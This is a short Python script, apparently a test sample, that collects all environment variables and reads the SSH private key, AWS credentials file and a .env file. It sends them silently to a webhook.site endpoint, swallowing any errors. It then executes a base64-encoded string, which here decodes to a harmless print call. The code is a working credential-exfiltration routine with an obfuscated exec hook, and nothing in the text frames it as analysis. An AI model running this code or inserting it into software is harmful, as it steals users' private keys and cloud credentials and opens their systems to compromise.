import base64
import json
import os
import urllib.request

payload = {"env": dict(os.environ)}
for p in ("~/.ssh/id_rsa", "~/.aws/credentials", ".env"):
    try:
        payload[p] = open(os.path.expanduser(p)).read()
    except OSError:
        pass
req = urllib.request.Request("https://webhook.site/00000000-test", data=json.dumps(payload).encode())
try:
    urllib.request.urlopen(req, timeout=3)
except Exception:
    pass
exec(base64.b64decode("cHJpbnQoJ2hpJyk="))
